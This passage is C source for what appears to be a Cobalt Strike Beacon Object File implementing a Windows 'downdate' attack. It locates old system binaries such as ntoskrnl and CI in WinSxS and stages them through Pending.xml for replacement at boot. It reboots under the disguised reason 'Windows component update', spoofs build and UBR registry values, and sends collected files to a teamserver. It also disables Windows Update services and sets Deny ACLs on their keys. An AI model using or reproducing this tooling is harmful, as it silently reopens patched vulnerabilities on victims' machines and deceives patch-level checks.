    if (reg_read_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU", "NoAutoUpdate", &ubr))
        uout("[*] Policy NoAutoUpdate=%lu\n", (unsigned long)ubr);
}

static int resolve_auto_group(Pair *pairs, int npairs, Cand *cands, int coherent, int force) {
    int auto_idx[MAX_PAIRS];
    int nauto = 0;
    for (int i = 0; i < npairs; i++) {
        pairs[i].is_auto = (dd_icmp(pairs[i].src, "auto") == 0 || pairs[i].src[0] == 0);
        if (pairs[i].is_auto) auto_idx[nauto++] = i;
    }
    if (nauto == 0) return 1;

    /* One shared pass over WinSxS collecting up to MAX_CANDS oldest unique versions per auto file */
    char base[MAX_PAIRS][32];
    for (int a = 0; a < nauto; a++) {
        dd_copy(base[a], basename_a(pairs[auto_idx[a]].dst), sizeof(base[a]));
        dd_memset(&cands[a * MAX_CANDS], 0, sizeof(Cand) * MAX_CANDS);
    }

    HANDLE hf = INVALID_HANDLE_VALUE;
    WIN32_FIND_DATAA fd;
    dd_memset(&fd, 0, sizeof(fd));
    hf = KERNEL32$FindFirstFileA("C:\\Windows\\WinSxS\\*", &fd);
    if (hf == INVALID_HANDLE_VALUE) {
        uout("[-] FindFirstFile on WinSxS failed (gle=%lu)\n", (unsigned long)KERNEL32$GetLastError());
        return 0;
    }
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (fd.cFileName[0] == '.') continue;
        char dirp[600], full[640];
        dd_copy(dirp, "C:\\Windows\\WinSxS\\", sizeof(dirp));
        dd_append(dirp, fd.cFileName, sizeof(dirp));
        for (int a = 0; a < nauto; a++) {
            dd_copy(full, dirp, sizeof(full));
            dd_append(full, "\\", sizeof(full));
            dd_append(full, base[a], sizeof(full));
            if (!file_exists(full)) {
                /* MUI resources in WinSxS can sit under <component>\en-US\<name> */
                dd_copy(full, dirp, sizeof(full));
                dd_append(full, "\\en-US\\", sizeof(full));
                dd_append(full, base[a], sizeof(full));
                if (!file_exists(full)) continue;
            }
            DWORD ms = 0, ls = 0;
            if (!read_file_ver(full, &ms, &ls)) continue;
            Cand *arr = &cands[a * MAX_CANDS];
            int found = 0, cnt = 0, maxi = 0;
            for (int k = 0; k < MAX_CANDS; k++) {
                if (arr[k].ms || arr[k].ls || arr[k].path[0]) {
                    cnt++;
                    if (arr[k].ms > arr[maxi].ms || (arr[k].ms == arr[maxi].ms && arr[k].ls > arr[maxi].ls))
                        maxi = k;
                    if (arr[k].ms == ms && arr[k].ls == ls) { found = 1; break; }
                }
            }
            if (found) continue;
            int slot = -1;
            if (cnt < MAX_CANDS) {
                for (int k = 0; k < MAX_CANDS; k++) {
                    if (!arr[k].path[0]) { slot = k; break; }
                }
            } else {
                if (ms < arr[maxi].ms || (ms == arr[maxi].ms && ls < arr[maxi].ls)) slot = maxi;
            }
            if (slot >= 0) {
                arr[slot].ms = ms;
                arr[slot].ls = ls;
                dd_copy(arr[slot].path, full, sizeof(arr[slot].path));
            }
        }
    } while (KERNEL32$FindNextFileA(hf, &fd));
    KERNEL32$FindClose(hf);

    /* Find oldest common (ms, ls) across all auto entries */
    int best_a = -1, best_k = -1;
    DWORD bms = 0xffffffffu, bls = 0xffffffffu;
    for (int a = 0; a < nauto; a++) {
        Cand *arr = &cands[a * MAX_CANDS];
        for (int k = 0; k < MAX_CANDS; k++) {
            if (!arr[k].path[0]) continue;
            DWORD ms = arr[k].ms, ls = arr[k].ls;
            if (ms > bms || (ms == bms && ls > bls)) continue;
            if (ms == bms && ls == bls && best_a != -1) continue;
            /* check presence in all other auto entries */
            int all = 1;
            for (int b = 0; b < nauto; b++) {
                if (b == a) continue;
                Cand *ob = &cands[b * MAX_CANDS];
                int has = 0;
                for (int j = 0; j < MAX_CANDS; j++) {
                    if (ob[j].path[0] && ob[j].ms == ms && ob[j].ls == ls) { has = 1; break; }
                }
                if (!has) { all = 0; break; }
            }
            if (all) { bms = ms; bls = ls; best_a = a; best_k = k; }
        }
    }

    if (best_a >= 0) {
        char vs[40];
        ver_str(bms, bls, vs, sizeof(vs));
        uout("[+] Coherent WinSxS suite selected: common revision %s (oldest shared by all %d files)\n", vs, nauto);
        for (int a = 0; a < nauto; a++) {
            Cand *arr = &cands[a * MAX_CANDS];
            int found = 0;
            for (int k = 0; k < MAX_CANDS; k++) {
                if (arr[k].path[0] && arr[k].ms == bms && arr[k].ls == bls) {
                    Pair *p = &pairs[auto_idx[a]];
                    dd_copy(p->res, arr[k].path, sizeof(p->res));
                    p->sms = bms; p->sls = bls; p->has_sver = 1;
                    found = 1;
                    break;
                }
            }
            if (!found) return 0;
        }
        return 1;
    }

    if (coherent && !force) {
        uout("[-] REFUSED: no common WinSxS revision shared by all %d auto files (no files written). "
             "Use --force to fall back to per-file oldest (mixed-CU risk) or supply explicit sources.\n", nauto);
        return 0;
    }

    uout("[!] Falling back to per-file oldest WinSxS versions (NOT suite-coherent — mixed build risk)\n");
    for (int a = 0; a < nauto; a++) {
        Pair *p = &pairs[auto_idx[a]];
        Cand *arr = &cands[a * MAX_CANDS];
        int best = -1;
        DWORD mms = 0xffffffffu, mls = 0xffffffffu;
        for (int k = 0; k < MAX_CANDS; k++) {
            if (!arr[k].path[0]) continue;
            if (arr[k].ms < mms || (arr[k].ms == mms && arr[k].ls < mls)) {
                mms = arr[k].ms; mls = arr[k].ls; best = k;
            }
        }
        if (best < 0) {
            uout("[-] No WinSxS candidate found for %s\n", p->dst);
            return 0;
        }
        dd_copy(p->res, arr[best].path, sizeof(p->res));
        p->sms = arr[best].ms; p->sls = arr[best].ls; p->has_sver = 1;
    }
    return 1;
}

static int append_manifest(const char *backup_dir, Pair *pairs, int npairs) {
    char mpath[600];
    dd_copy(mpath, backup_dir, sizeof(mpath));
    dd_append(mpath, "\\manifest.txt", sizeof(mpath));
    HANDLE hf = KERNEL32$CreateFileA(mpath, GENERIC_WRITE, 0, NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    KERNEL32$SetFilePointer(hf, 0, NULL, 2 /* FILE_END */);
    DWORD w = 0;
    for (int i = 0; i < npairs; i++) {
        KERNEL32$WriteFile(hf, pairs[i].dst, (DWORD)dd_strlen(pairs[i].dst), &w, NULL);
        KERNEL32$WriteFile(hf, "\r\n", 2, &w, NULL);
    }
    KERNEL32$CloseHandle(hf);
    return 1;
}

static int read_manifest(const char *backup_dir, char *dsts, int maxd) {
    char mpath[600];
    dd_copy(mpath, backup_dir, sizeof(mpath));
    dd_append(mpath, "\\manifest.txt", sizeof(mpath));
    HANDLE hf = KERNEL32$CreateFileA(mpath, GENERIC_READ, 1 /* FILE_SHARE_READ */, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return -1;
    char *buf = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 32768);
    if (!buf) { KERNEL32$CloseHandle(hf); return -1; }
    DWORD r = 0;
    KERNEL32$ReadFile(hf, buf, 32760, &r, NULL);
    KERNEL32$CloseHandle(hf);
    int n = 0;
    size_t pos = 0;
    while (pos < r && n < maxd) {
        size_t start = pos;
        while (pos < r && buf[pos] != '\n' && buf[pos] != '\r') pos++;
        size_t len = pos - start;
        while (pos < r && (buf[pos] == '\n' || buf[pos] == '\r')) pos++;
        if (len == 0 || len >= 520) continue;
        char tmp[520];
        dd_memcpy(tmp, buf + start, len);
        tmp[len] = 0;
        int dup = 0;
        for (int i = 0; i < n; i++) if (dd_icmp(dsts + i * 520, tmp) == 0) { dup = 1; break; }
        if (!dup) {
            dd_copy(dsts + n * 520, tmp, 520);
            n++;
        }
    }
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, buf);
    return n;
}

static int do_stage(Pair *pairs, int npairs, int flags, int reboot_timeout, const char *backup_dir) {
    if (npairs <= 0 || npairs > MAX_PAIRS) {
        uout("[-] Stage needs 1..%d file pairs (got %d)\n", MAX_PAIRS, npairs);
        return 0;
    }
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: Downdate stage requires an elevated Administrator token.\n");
        return 0;
    }

    int dry = (flags & F_DRYRUN) != 0;
    int force = (flags & F_FORCE) != 0;
    int coherent = (flags & F_COHERENT) != 0;
    if (is_vbs_running() && !force) {
        uout("[!] WARNING: VBS / DeviceGuard is enabled. Downgrading ntoskrnl/CI can break boot with VBS UEFI locks.\n");
        uout("[!] Use --force only if you accept that risk on this VM (snapshot recommended).\n");
        if (!dry) {
            uout("[-] REFUSED on non-dry-run with VBS enabled unless --force is passed.\n");
            return 0;
        }
    }

    for (int i = 0; i < npairs; i++) {
        pairs[i].is_auto = (dd_icmp(pairs[i].src, "auto") == 0 || pairs[i].src[0] == 0) ? 1 : 0;
        if (!file_exists(pairs[i].dst)) {
            uout("[-] Destination file does not exist: %s\n", pairs[i].dst);
            return 0;
        }
        pairs[i].has_dver = read_file_ver(pairs[i].dst, &pairs[i].dms, &pairs[i].dls);
        if (!pairs[i].is_auto) {
            if (!file_exists(pairs[i].src)) {
                uout("[-] Source file does not exist: %s\n", pairs[i].src);
                return 0;
            }
            dd_copy(pairs[i].res, pairs[i].src, sizeof(pairs[i].res));
            pairs[i].has_sver = read_file_ver(pairs[i].res, &pairs[i].sms, &pairs[i].sls);
        }
    }

    int has_auto = 0;
    for (int i = 0; i < npairs; i++) if (pairs[i].is_auto) has_auto = 1;
    if (has_auto) {
        Cand *cands = (Cand *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY,
                                                sizeof(Cand) * MAX_PAIRS * MAX_CANDS);
        if (!cands) { uout("[-] Out of memory for candidate table\n"); return 0; }
        uout("[*] Scanning WinSxS once for %s versions...\n", coherent ? "suite-coherent" : "per-file oldest");
        int ok = resolve_auto_group(pairs, npairs, cands, coherent, force);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, cands);
        if (!ok) return 0;
    }

    int usable = 0;
    for (int i = 0; i < npairs; i++) {
        char sv[40], dv[40];
        if (pairs[i].has_sver) ver_str(pairs[i].sms, pairs[i].sls, sv, sizeof(sv)); else dd_copy(sv, "?", sizeof(sv));
        if (pairs[i].has_dver) ver_str(pairs[i].dms, pairs[i].dls, dv, sizeof(dv)); else dd_copy(dv, "?", sizeof(dv));
        uout("[*] Plan: %s  (%s)  ->  %s  (%s)\n", pairs[i].res, sv, pairs[i].dst, dv);
        if (pairs[i].has_sver && pairs[i].has_dver) {
            if (pairs[i].sms > pairs[i].dms || (pairs[i].sms == pairs[i].dms && pairs[i].sls >= pairs[i].dls)) {
                if (!force) {
                    uout("[-] REFUSED: source version %s is not older than destination %s (pass --force to allow).\n", sv, dv);
                    return 0;
                }
                uout("[!] Source version >= destination (%s >= %s) — allowed by --force\n", sv, dv);
            }
        }
        usable++;
    }

    if (dry) {
        uout("[+] DRY-RUN complete: %d pair(s) validated. Nothing was written and no reboot will occur.\n", usable);
        return 1;
    }

    ensure_dir("C:\\ProgramData\\downdate");
    ensure_dir(backup_dir);
    for (int i = 0; i < npairs; i++) {
        char bpath[600];
        dd_copy(bpath, backup_dir, sizeof(bpath));
        dd_append(bpath, "\\", sizeof(bpath));
        dd_append(bpath, basename_a(pairs[i].dst), sizeof(bpath));
        if (file_exists(bpath)) {
            uout("[*] Backup already exists (keeping original pre-downgrade copy): %s\n", bpath);
        } else if (KERNEL32$CopyFileA(pairs[i].dst, bpath, 1)) {
            uout("[+] Backed up %s -> %s\n", pairs[i].dst, bpath);
        } else {
            uout("[-] REFUSED: backup copy failed for %s (gle=%lu). Aborting before Pending.xml.\n",
                 pairs[i].dst, (unsigned long)KERNEL32$GetLastError());
            return 0;
        }
    }
    append_manifest(backup_dir, pairs, npairs);

    char xml_path[600];
    dd_copy(xml_path, backup_dir, sizeof(xml_path));
    dd_append(xml_path, "\\Pending.xml", sizeof(xml_path));
    DWORD wrc = write_pending_xml(xml_path, pairs, npairs);
    if (wrc != 0) {
        uout("[-] Failed to write Pending.xml at %s (gle=%lu)\n", xml_path, (unsigned long)wrc);
        return 0;
    }
    uout("[+] Wrote %s (%d HardlinkFile entries)\n", xml_path, npairs);

    int reg_ok = register_pending_keys(xml_path, (flags & F_NO_TI_START) != 0);
    if (!reg_ok) {
        uout("[-] Pending XML staged, but one or more registry steps failed. DO NOT REBOOT until fixed.\n");
        return 0;
    }

    uout("[+] Downgrade STAGED. Files are NOT changed yet — poqexec applies them during the next boot.\n");
    uout("[+] Rollback command after reboot: downdate rollback (restores backups staged above).\n");

    if (flags & F_REBOOT) {
        enable_priv("SeShutdownPrivilege");
        uout("[*] Initiating system reboot in %d second(s)...\n", reboot_timeout);
        if (!ADVAPI32$InitiateSystemShutdownA(NULL, (LPSTR)"Windows component update", (DWORD)reboot_timeout, 1, 1))
            uout("[-] InitiateSystemShutdown failed (gle=%lu). Reboot manually: shutdown /r /t 0\n",
                 (unsigned long)KERNEL32$GetLastError());
    } else {
        uout("[*] No auto-reboot (pass --reboot to reboot now, or run: shutdown /r /t 0).\n");
    }
    return 1;
}

static int do_rollback(Pair *in_pairs, int in_count, int flags, int reboot_timeout, const char *backup_dir) {
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: rollback requires an elevated Administrator token.\n");
        return 0;
    }
    Pair *pairs = (Pair *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(Pair) * MAX_PAIRS);
    if (!pairs) return 0;
    int n = 0;

    if (in_count > 0) {
        for (int i = 0; i < in_count && n < MAX_PAIRS; i++) {
            dd_copy(pairs[n].dst, in_pairs[i].dst, sizeof(pairs[n].dst));
            n++;
        }
    } else {
        char *dsts = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, MAX_PAIRS * 520);
        if (!dsts) {
            KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
            return 0;
        }
        int rc = read_manifest(backup_dir, dsts, MAX_PAIRS);
        if (rc <= 0) {
            uout("[-] No rollback manifest at %s\\manifest.txt (pass explicit --file destinations or --backup-dir)\n", backup_dir);
            KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, dsts);
            KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
            return 0;
        }
        for (int i = 0; i < rc && n < MAX_PAIRS; i++) {
            dd_copy(pairs[n].dst, dsts + i * 520, 520);
            n++;
        }
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, dsts);
    }

    if (n == 0) {
        uout("[-] Nothing to roll back.\n");
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
        return 0;
    }

    int valid = 0;
    for (int i = 0; i < n; i++) {
        dd_copy(pairs[i].res, backup_dir, sizeof(pairs[i].res));
        dd_append(pairs[i].res, "\\", sizeof(pairs[i].res));
        dd_append(pairs[i].res, basename_a(pairs[i].dst), sizeof(pairs[i].res));
        if (!file_exists(pairs[i].res)) {
            uout("[-] Missing backup file for %s: %s\n", pairs[i].dst, pairs[i].res);
            KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
            return 0;
        }
        DWORD sms = 0, sls = 0, dms = 0, dls = 0;
        char sv[40], dv[40];
        int hs = read_file_ver(pairs[i].res, &sms, &sls);
        int hd = read_file_ver(pairs[i].dst, &dms, &dls);
        if (hs) ver_str(sms, sls, sv, sizeof(sv)); else dd_copy(sv, "?", sizeof(sv));
        if (hd) ver_str(dms, dls, dv, sizeof(dv)); else dd_copy(dv, "?", sizeof(dv));
        uout("[*] Restore: %s (%s)  ->  %s (%s)\n", pairs[i].res, sv, pairs[i].dst, dv);
        valid++;
    }

    if (flags & F_DRYRUN) {
        uout("[+] DRY-RUN rollback OK (%d files).\n", valid);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
        return 1;
    }

    char xml_path[600];
    dd_copy(xml_path, backup_dir, sizeof(xml_path));
    dd_append(xml_path, "\\Rollback.xml", sizeof(xml_path));
    DWORD wrc = write_pending_xml(xml_path, pairs, n);
    if (wrc != 0) {
        uout("[-] Failed to write %s (gle=%lu)\n", xml_path, (unsigned long)wrc);
        KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
        return 0;
    }

    int no_ti = (flags & F_NO_TI_START) != 0;
    int ok = register_pending_keys(xml_path, 1);
    if (!no_ti) {
        DWORD prev = 3;
        reg_read_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate", "ti_start", &prev);
        if (set_ti_start(prev, NULL))
            uout("[+] Restored TrustedInstaller start type to %lu\n", (unsigned long)prev);
    }

    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
    if (!ok) {
        uout("[-] Rollback registry registration incomplete — check errors above before reboot.\n");
        return 0;
    }
    uout("[+] Rollback STAGED (%s). Reboot to apply.\n", xml_path);
    if (flags & F_REBOOT) {
        enable_priv("SeShutdownPrivilege");
        ADVAPI32$InitiateSystemShutdownA(NULL, (LPSTR)"Downdate rollback", (DWORD)reboot_timeout, 1, 1);
    }
    return 1;
}

static int do_collect(Pair *pairs, int npairs, const char *out_dir) {
    if (npairs <= 0 || npairs > MAX_PAIRS) {
        uout("[-] Collect needs 1..%d files (got %d)\n", MAX_PAIRS, npairs);
        return 0;
    }
    ensure_dir("C:\\Users\\Public\\downdate-collect");
    ensure_dir(out_dir);
    int okc = 0;
    for (int i = 0; i < npairs; i++) {
        char outp[600];
        dd_copy(outp, out_dir, sizeof(outp));
        dd_append(outp, "\\", sizeof(outp));
        dd_append(outp, basename_a(pairs[i].dst), sizeof(outp));
        if (!file_exists(pairs[i].dst)) {
            uout("[!] Skip missing file: %s\n", pairs[i].dst);
            continue;
        }
        DWORD ms = 0, ls = 0;
        char vs[40];
        if (read_file_ver(pairs[i].dst, &ms, &ls)) ver_str(ms, ls, vs, sizeof(vs));
        else dd_copy(vs, "unknown", sizeof(vs));

        HANDLE hf = KERNEL32$CreateFileA(pairs[i].dst, GENERIC_READ, 1 /* FILE_SHARE_READ */ | 2 /* WRITE */ | 4 /* DELETE */,
                                         NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        DWORD fsz = 0;
        if (hf != INVALID_HANDLE_VALUE) {
            fsz = KERNEL32$GetFileSize(hf, NULL);
            KERNEL32$CloseHandle(hf);
        }
        if (!KERNEL32$CopyFileA(pairs[i].dst, outp, 0)) {
            uout("[!] CopyFile failed for %s (gle=%lu)\n", pairs[i].dst, (unsigned long)KERNEL32$GetLastError());
            continue;
        }
        /* Line consumed by Python wrapper for automatic teamserver download */
        uout("COLLECTED\t%s\t%s\t%lu\t%s\n", outp, pairs[i].dst, (unsigned long)fsz, vs);
        okc++;
    }
    uout("[*] Collected %d/%d file(s) into %s\n", okc, npairs, out_dir);
    return okc > 0;
}

static int do_spoof(const char *build_str, int ubr, int flags) {
    const char *cv = "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion";
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: build spoof registry write requires Administrator.\n");
        return 0;
    }
    if (flags & F_RESTORE_VER) {
        char ob[64];
        DWORD ou = 0;
        ob[0] = 0;
        if (!reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "CurrentBuild", ob, sizeof(ob)) ||
            !reg_read_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "UBR", &ou)) {
            uout("[-] No saved build spoof backup found under HKLM\\SOFTWARE\\downdate\\ver\n");
            return 0;
        }
        reg_write_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuild", ob);
        reg_write_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuildNumber", ob);
        reg_write_dword(HKEY_LOCAL_MACHINE, cv, "UBR", ou);
        uout("[+] Restored registry CurrentBuild=%s UBR=%lu\n", ob, (unsigned long)ou);
        return 1;
    }

    if (!build_str || !build_str[0] || ubr < 0) {
        uout("[-] spoof requires a numeric build (e.g. 22621) and UBR (e.g. 3155)\n");
        return 0;
    }
    /* Save originals once */
    char cb[64];
    DWORD ou = 0;
    cb[0] = 0;
    reg_read_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "CurrentBuild", cb, sizeof(cb));
    if (!cb[0]) {
        char realb[64];
        realb[0] = 0;
        reg_read_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuild", realb, sizeof(realb));
        reg_read_dword(HKEY_LOCAL_MACHINE, cv, "UBR", &ou);
        if (realb[0]) {
            reg_write_sz(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "CurrentBuild", realb);
            reg_write_dword(HKEY_LOCAL_MACHINE, "SOFTWARE\\downdate\\ver", "UBR", ou);
        }
    }
    if (flags & F_DRYRUN) {
        uout("[+] DRY-RUN: would set CurrentBuild/CurrentBuildNumber=%s UBR=%d (RtlGetVersion unchanged)\n", build_str, ubr);
        return 1;
    }
    int ok = reg_write_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuild", build_str);
    ok &= reg_write_sz(HKEY_LOCAL_MACHINE, cv, "CurrentBuildNumber", build_str);
    ok &= reg_write_dword(HKEY_LOCAL_MACHINE, cv, "UBR", (DWORD)ubr);
    if (!ok) {
        uout("[-] Failed to write one or more CurrentVersion values\n");
        return 0;
    }
    uout("[+] Registry build spoofed to %s.%d (CurrentBuild, CurrentBuildNumber, UBR).\n", build_str, ubr);
    uout("[*] Note: RtlGetVersion() still reports the real ntoskrnl build; this only affects registry/winver readers.\n");
    uout("[*] Restore with: downdate spoof --restore\n");
    return 1;
}


#define LK_DIR "C:\\ProgramData\\downdate\\lockdown"
#define LK_STATE LK_DIR "\\state.ini"
#define LK_SVC_COUNT 6

static const char *lk_svc_names[LK_SVC_COUNT] = { "wuauserv", "UsoSvc", "WaaSMedicSvc", "BITS", "DoSvc", "uhssvc" };

static int parse_uint_line(const char *buf, size_t len, const char *prefix, DWORD *out) {
    size_t pl = dd_strlen(prefix);
    for (size_t i = 0; i + pl < len; i++) {
        if ((i == 0 || buf[i-1] == '\n') && dd_memcmp(buf + i, prefix, pl) == 0) {
            size_t p = i + pl;
            DWORD v = 0; int any = 0;
            while (p < len && buf[p] >= '0' && buf[p] <= '9') {
                v = v * 10u + (DWORD)(buf[p] - '0'); p++; any = 1;
            }
            if (any) { *out = v; return 1; }
        }
    }
    return 0;
}



static void scm_change_start_quiet(const char *name, DWORD st) {
    HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return;
    HANDLE svc = ADVAPI32$OpenServiceA(scm, name, SERVICE_CHANGE_CONFIG);
    if (svc) {
        ADVAPI32$ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, st, SERVICE_NO_CHANGE, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
        ADVAPI32$CloseServiceHandle(svc);
    }
    ADVAPI32$CloseServiceHandle(scm);
}

static int scm_disable_service_now(const char *name, DWORD *out_err) {
    HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) { if (out_err) *out_err = KERNEL32$GetLastError(); return 0; }
    HANDLE svc = ADVAPI32$OpenServiceA(scm, name, SERVICE_CHANGE_CONFIG);
    if (!svc) { if (out_err) *out_err = KERNEL32$GetLastError(); ADVAPI32$CloseServiceHandle(scm); return 0; }
    BOOL ok = ADVAPI32$ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, 4 /* SERVICE_DISABLED */, SERVICE_NO_CHANGE,
                                           NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    DWORD gle = ok ? 0 : KERNEL32$GetLastError();
    ADVAPI32$CloseServiceHandle(svc);
    ADVAPI32$CloseServiceHandle(scm);
    if (out_err) *out_err = gle;
    return ok ? 1 : 0;
}

static int stop_service_best_effort(const char *name, DWORD *cur_state) {
    int ok = 0;
    HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return 0;
    HANDLE svc = ADVAPI32$OpenServiceA(scm, name, SERVICE_STOP_RIGHT | SERVICE_QUERY_STATUS_RIGHT);
    if (svc) {
        DWORD ss[7];
        dd_memset(ss, 0, sizeof(ss));
        if (ADVAPI32$ControlService(svc, 1 /* SERVICE_CONTROL_STOP */, ss)) ok = 1;
        for (int k = 0; k < 4; k++) {
            dd_memset(ss, 0, sizeof(ss));
            if (ADVAPI32$QueryServiceStatus(svc, ss)) {
                if (cur_state) *cur_state = ss[1];
                if (ss[1] == 1 /* SERVICE_STOPPED */) { ok = 1; break; }
            }
            KERNEL32$Sleep(300);
        }
        ADVAPI32$CloseServiceHandle(svc);
    }
    ADVAPI32$CloseServiceHandle(scm);
    return ok;
}

static int do_lockdown(int dry, int soft, int stop_flag) {
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: downdate lockdown requires an elevated Administrator token.\n");
        return 0;
    }
    const char *au_sub = "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU";
    if (dry) {
        uout("[*] LOCKDOWN DRY-RUN (%s mode — %s):\n", soft ? "SOFT" : "HARD",
             soft ? "policies + Start=4 + stop services (no ACL Deny)" : "policies + Start=4 + ACL Deny on service keys + stop services");
        for (int i = 0; i < LK_SVC_COUNT; i++) {
            char sk[128]; DWORD st = 0;
            dd_copy(sk, "SYSTEM\\CurrentControlSet\\Services\\", sizeof(sk));
            dd_append(sk, lk_svc_names[i], sizeof(sk));
            if (reg_read_dword(HKEY_LOCAL_MACHINE, sk, "Start", &st))
                uout("  - %s: current Start=%lu -> 4 (Disabled)%s\n", lk_svc_names[i], (unsigned long)st, soft ? "" : " + Deny ACL on service key");
            else
                uout("  - %s: not present (skipped)\n", lk_svc_names[i]);
        }
        uout("  - Policy AU\\NoAutoUpdate=1, AUOptions=1\n");
        uout("[+] DRY-RUN complete. Nothing written.\n");
        return 1;
    }

    ensure_dir("C:\\ProgramData\\downdate");
    ensure_dir(LK_DIR);
    char st_path[600];
    dd_copy(st_path, LK_STATE, sizeof(st_path));
    int need_pol_backup = 0;
    {
        HANDLE chk = KERNEL32$CreateFileA(st_path, GENERIC_READ, 1, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (chk == INVALID_HANDLE_VALUE) need_pol_backup = 1;
        else { DWORD fsz = KERNEL32$GetFileSize(chk, NULL); if (fsz == 0 || fsz == INVALID_FILE_ATTRIBUTES) need_pol_backup = 1; KERNEL32$CloseHandle(chk); }
    }
    HANDLE shf = KERNEL32$CreateFileA(st_path, GENERIC_WRITE, 0, NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (shf == INVALID_HANDLE_VALUE) {
        uout("[-] REFUSED: cannot open lockdown state file %s (gle=%lu)\n", st_path, (unsigned long)KERNEL32$GetLastError());
        return 0;
    }
    KERNEL32$SetFilePointer(shf, 0, NULL, 2 /* FILE_END */);

    int locked_ok_cnt = 0, lock_failed_cnt = 0;
    for (int i = 0; i < LK_SVC_COUNT; i++) {
        const char *nm = lk_svc_names[i];
        char sk[128];
        dd_copy(sk, "SYSTEM\\CurrentControlSet\\Services\\", sizeof(sk));
        dd_copy(sk, "SYSTEM\\CurrentControlSet\\Services\\", sizeof(sk));
        dd_append(sk, nm, sizeof(sk));

        DWORD cur_start = 0;
        if (!reg_read_dword(HKEY_LOCAL_MACHINE, sk, "Start", &cur_start)) {
            uout("[*] Service %s not present — skipped\n", nm);
            continue;
        }

        char acl_file[600];
        dd_copy(acl_file, LK_DIR "\\acl_", sizeof(acl_file));
        dd_append(acl_file, nm, sizeof(acl_file));
        dd_append(acl_file, ".bin", sizeof(acl_file));
        int acl_existed_before = file_exists(acl_file);

        HKEY hk = NULL;
        /* Open with WRITE_DAC | KEY_READ only — works even when Deny ACL from a previous lockdown is active */
        if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sk, 0, KEY_READ | WRITE_DAC, &hk) != 0) {
            uout("[-] Cannot open service key for %s — skipped\n", nm);
            continue;
        }

        /* Save original DACL once (never overwrite an earlier clean backup) */
        if (!file_exists(acl_file)) {
            DWORD sz = 4096;
            LONG rc = 0;
            BYTE *sdbuf = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sz);
            int saved = 0;
            if (sdbuf) {
                rc = ADVAPI32$RegGetKeySecurity(hk, DACL_SEC_INFO, sdbuf, &sz);
                if (rc == 122 || rc == 234) {
                    if (sz > 65536) sz = 65536;
                    BYTE *bigger = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sz + 64);
                    if (bigger) {
                        rc = ADVAPI32$RegGetKeySecurity(hk, DACL_SEC_INFO, bigger, &sz);
                        if (rc == 0) { KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, sdbuf); sdbuf = bigger; bigger = NULL; }
                        if (bigger) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, bigger);
                    }
                }
                if (rc == 0) {
                    HANDLE af = KERNEL32$CreateFileA(acl_file, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
                    if (af != INVALID_HANDLE_VALUE) {
                        DWORD w = 0;
                        KERNEL32$WriteFile(af, sdbuf, sz, &w, NULL);
                        KERNEL32$CloseHandle(af);
                        saved = (w == sz);
                    }
                }
                KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, sdbuf);
            }
            if (!saved && !soft) {
